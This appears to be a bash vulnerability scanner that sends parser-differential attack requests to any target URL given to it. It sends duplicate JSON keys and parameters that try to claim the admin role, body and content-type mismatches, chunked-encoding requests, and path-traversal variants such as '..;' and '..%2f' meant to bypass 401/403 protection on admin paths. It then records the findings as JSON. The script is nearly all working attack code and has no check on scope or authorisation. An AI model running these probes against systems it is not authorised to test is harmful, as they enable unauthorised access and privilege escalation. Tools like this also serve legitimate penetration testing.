#!/usr/bin/env bash
set -euo pipefail

usage() {
  echo "Usage: $0 <target> <output_dir>"
  echo "  target     - URL or domain to test for parser differential vulnerabilities"
  echo "  output_dir - Directory for output files"
  echo ""
  echo "Exit codes:"
  echo "  0 - Success"
  echo "  1 - General error"
  echo "  3 - Rate limited"
  echo "  4 - Tool crash"
  echo "  5 - Fatal error"
  exit 1
}

[ $# -lt 2 ] && usage

TARGET="$1"
OUTPUT_DIR="$2"

mkdir -p "$OUTPUT_DIR"

for tool in curl jq; do
  if ! command -v "$tool" &>/dev/null; then
    echo "[ERROR] Required tool not found: $tool" >&2
    exit 5
  fi
done

if [[ "$TARGET" != http* ]]; then
  TARGET="https://$TARGET"
fi

TIMESTAMP=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
FINDINGS=()

record_finding() {
  local test_name="$1"
  local url="$2"
  local vulnerable="$3"
  local severity="$4"
  local detail="$5"
  local response_snippet="$6"

  local url_safe detail_safe snippet_safe
  url_safe=$(echo "$url" | sed 's/"/\\"/g')
  detail_safe=$(echo "$detail" | sed 's/"/\\"/g')
  snippet_safe=$(echo "$response_snippet" | sed 's/"/\\"/g' | head -c 300)

  echo "{\"test\":\"$test_name\",\"url\":\"$url_safe\",\"vulnerable\":$vulnerable,\"severity\":\"$severity\",\"detail\":\"$detail_safe\",\"response_snippet\":\"$snippet_safe\"}"
}

# Test 1: JSON duplicate key parsing
test_json_duplicate_key() {
  local base="$1"

  local JSON_ENDPOINTS=("/api/user" "/api/users" "/api/login" "/api/auth" "/api/v1/user" "/user" "/users")

  for path in "${JSON_ENDPOINTS[@]}"; do
    local url="${base%/}${path}"
    local code
    code=$(curl -sk -m 10 -o /dev/null -w "%{http_code}" "$url" 2>/dev/null) || true
    [ "$code" = "000" ] || [ "$code" = "404" ] && continue

    echo "[*] Testing JSON duplicate keys on: $url" >&2

    # Send JSON with duplicate keys - test if one overrides the other
    local response_admin response_guest
    response_admin=$(curl -sk -m 15 \
      -X POST \
      -H "Content-Type: application/json" \
      -d '{"username":"admin","username":"guest"}' \
      "$url" 2>/dev/null || true)

    response_guest=$(curl -sk -m 15 \
      -X POST \
      -H "Content-Type: application/json" \
      -d '{"username":"guest"}' \
      "$url" 2>/dev/null || true)

    local vulnerable=false
    local detail="JSON duplicate key test performed"

    # Check if responses differ (might indicate different parsing)
    if [ "$response_admin" != "$response_guest" ] && [ -n "$response_admin" ]; then
      vulnerable=true
      detail="JSON duplicate key causes different server behavior - potential parser confusion. First key vs last key may differ between layers."
    fi

    # Test role escalation via duplicate key
    local response_role
    response_role=$(curl -sk -m 15 \
      -X POST \
      -H "Content-Type: application/json" \
      -d '{"role":"user","role":"admin"}' \
      "$url" 2>/dev/null || true)

    if echo "$response_role" | grep -qi "admin\|privilege\|elevated"; then
      vulnerable=true
      detail="JSON duplicate key 'role' may allow privilege escalation: admin role reflected in response"
    fi

    FINDINGS+=("$(record_finding "json_duplicate_key" "$url" "$vulnerable" "high" "$detail" "$(echo "$response_admin" | head -c 200)")")
    break  # Test first responding endpoint
  done
}

# Test 2: Content-Type confusion (JSON body with XML Content-Type)
test_content_type_confusion() {
  local base="$1"

  local API_ENDPOINTS=("/api/login" "/api/user" "/api/v1/data" "/api/submit")

  for path in "${API_ENDPOINTS[@]}"; do
    local url="${base%/}${path}"
    local code
    code=$(curl -sk -m 10 -o /dev/null -w "%{http_code}" "$url" 2>/dev/null) || true
    [ "$code" = "000" ] || [ "$code" = "404" ] && continue

    echo "[*] Testing Content-Type confusion on: $url" >&2

    # Send XML body with JSON Content-Type
    local json_response xml_as_json_response
    json_response=$(curl -sk -m 15 \
      -X POST \
      -H "Content-Type: application/json" \
      -d '{"username":"test","password":"test123"}' \
      "$url" 2>/dev/null || true)

    xml_as_json_response=$(curl -sk -m 15 \
      -X POST \
      -H "Content-Type: application/json" \
      -d '<?xml version="1.0"?><root><username>test</username><password>test123</password></root>' \
      "$url" 2>/dev/null || true)

    local vulnerable=false
    local detail="Content-Type confusion test performed"

    if [ "$xml_as_json_response" != "$json_response" ] && echo "$xml_as_json_response" | grep -qvE "^(4|5)[0-9][0-9]|error|Error|invalid|Invalid"; then
      vulnerable=true
      detail="Server accepts XML body with JSON Content-Type - potential content-type confusion"
    fi

    # Test JSON body with XML Content-Type
    local xml_ct_response
    xml_ct_response=$(curl -sk -m 15 \
      -X POST \
      -H "Content-Type: application/xml" \
      -d '{"username":"test","password":"test123"}' \
      "$url" 2>/dev/null || true)

    if echo "$xml_ct_response" | grep -qi "json\|username\|logged"; then
      vulnerable=true
      detail="Server processes JSON body with XML Content-Type - parser confusion detected"
    fi

    FINDINGS+=("$(record_finding "content_type_confusion" "$url" "$vulnerable" "medium" "$detail" "$(echo "$xml_ct_response" | head -c 200)")")
    break
  done
}

# Test 3: URL path parser differential
test_url_path_confusion() {
  local base="$1"

  local PROTECTED_PATHS=("/admin" "/admin/dashboard" "/api/admin" "/internal" "/management")

  for path in "${PROTECTED_PATHS[@]}"; do
    local url="${base%/}${path}"
    local normal_code
    normal_code=$(curl -sk -m 10 -o /dev/null -w "%{http_code}" --max-redirs 0 "$url" 2>/dev/null) || true

    echo "[*] Testing URL path confusion for: $url (normal=$normal_code)" >&2

    # Path traversal variations
    local TRAVERSAL_VARIANTS=(
      "${base%/}/api/users/..;${path}"
      "${base%/}/api/users/..%2f${path#/}"
      "${base%/}/api/users/../${path#/}"
      "${base%/}${path}%09"
      "${base%/}${path}%20"
      "${base%/}${path}/"
      "${base%/}${path}//"
      "${base%/}${path}?"
    )

    for variant_url in "${TRAVERSAL_VARIANTS[@]}"; do
      local variant_code
      variant_code=$(curl -sk -m 10 -o /dev/null -w "%{http_code}" --max-redirs 0 "$variant_url" 2>/dev/null) || true

      local vulnerable=false
      local severity="info"
      local detail="Path: $variant_url → HTTP $variant_code (normal: $normal_code)"

      # If bypassing a 401/403 to get 200
      if [ "$normal_code" = "401" ] || [ "$normal_code" = "403" ]; then
        if [ "$variant_code" = "200" ]; then
          vulnerable=true
          severity="critical"
          detail="Path traversal bypass: $variant_url returns HTTP 200 (normal path returns $normal_code)"
        fi
      fi

      FINDINGS+=("$(record_finding "url_path_confusion_${path//\//_}" "$variant_url" "$vulnerable" "$severity" "$(echo "$detail" | sed 's/"/\\"/g')" "")")
    done
  done
}

# Test 4: Chunk encoding obfuscation
test_chunked_encoding() {
  local url="$1"

  echo "[*] Testing chunked encoding obfuscation on: $url" >&2

  # Normal request baseline
  local normal_code
  normal_code=$(curl -sk -m 15 -o /dev/null -w "%{http_code}" "$url" 2>/dev/null) || true

  # Chunked request with obfuscated Transfer-Encoding
  local chunk_code
  chunk_code=$(curl -sk -m 15 -o /dev/null -w "%{http_code}" \
    -X POST \
    -H "Transfer-Encoding: chunked" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    --data-binary $'5\r\nhello\r\n0\r\n\r\n' \
    "$url" 2>/dev/null) || true

  local vulnerable=false
  local detail="Chunked encoding test: normal=$normal_code, chunked=$chunk_code"

  if [ "$normal_code" != "$chunk_code" ] && [ "$chunk_code" != "000" ]; then
    vulnerable=true
    detail="Different response with chunked encoding - potential parser differential"
  fi

  FINDINGS+=("$(record_finding "chunked_encoding_obfuscation" "$url" "$vulnerable" "medium" "$detail" "")")
}

# Test 5: Parameter pollution
test_parameter_pollution() {
  local base="$1"

  local PARAM_ENDPOINTS=("/api/users" "/api/search" "/search" "/api/v1/users")

  for path in "${PARAM_ENDPOINTS[@]}"; do
    local url="${base%/}${path}"
    local code
    code=$(curl -sk -m 10 -o /dev/null -w "%{http_code}" "$url" 2>/dev/null) || true
    [ "$code" = "000" ] || [ "$code" = "404" ] && continue

    echo "[*] Testing parameter pollution on: $url" >&2

    # HPP test - duplicate parameters
    local single_response hpp_response
    single_response=$(curl -sk -m 15 "${url}?role=user" 2>/dev/null | head -c 300 || true)
    hpp_response=$(curl -sk -m 15 "${url}?role=user&role=admin" 2>/dev/null | head -c 300 || true)

    local vulnerable=false
    local detail="Parameter pollution test performed"

    if [ "$single_response" != "$hpp_response" ]; then
      if echo "$hpp_response" | grep -qi "admin\|elevated\|privilege"; then
        vulnerable=true
        detail="HTTP Parameter Pollution: duplicate 'role' parameter changes behavior - potential privilege escalation"
      else
        detail="HTTP Parameter Pollution: duplicate parameters cause different response"
      fi
    fi

    FINDINGS+=("$(record_finding "parameter_pollution" "$url" "$vulnerable" "high" "$detail" "$(echo "$hpp_response" | head -c 200)")")
    break
  done
}

echo "[*] Starting parser differential check on $TARGET" >&2

test_json_duplicate_key "$TARGET"
test_content_type_confusion "$TARGET"
test_url_path_confusion "$TARGET"
test_chunked_encoding "$TARGET"
test_parameter_pollution "$TARGET"

FINDINGS_JSON=$(printf '%s\n' "${FINDINGS[@]}" | jq -s '.')
VULNERABLE_COUNT=$(echo "$FINDINGS_JSON" | jq '[.[] | select(.vulnerable == true)] | length')
CRITICAL_COUNT=$(echo "$FINDINGS_JSON" | jq '[.[] | select(.severity == "critical")] | length')

cat > "$OUTPUT_DIR/parser_diff_results.json" <<EOF
{
  "scan_type": "parser_diff_check",
  "target": "$TARGET",
  "timestamp": "$TIMESTAMP",
  "summary": {
    "total_tests": ${#FINDINGS[@]},
    "vulnerable_count": $VULNERABLE_COUNT,
    "critical_count": $CRITICAL_COUNT
  },
  "findings": $FINDINGS_JSON
}
EOF

echo "[*] Parser differential check complete. Results: $OUTPUT_DIR/parser_diff_results.json" >&2
echo "[*] Vulnerable findings: $VULNERABLE_COUNT (Critical: $CRITICAL_COUNT)" >&2

exit 0
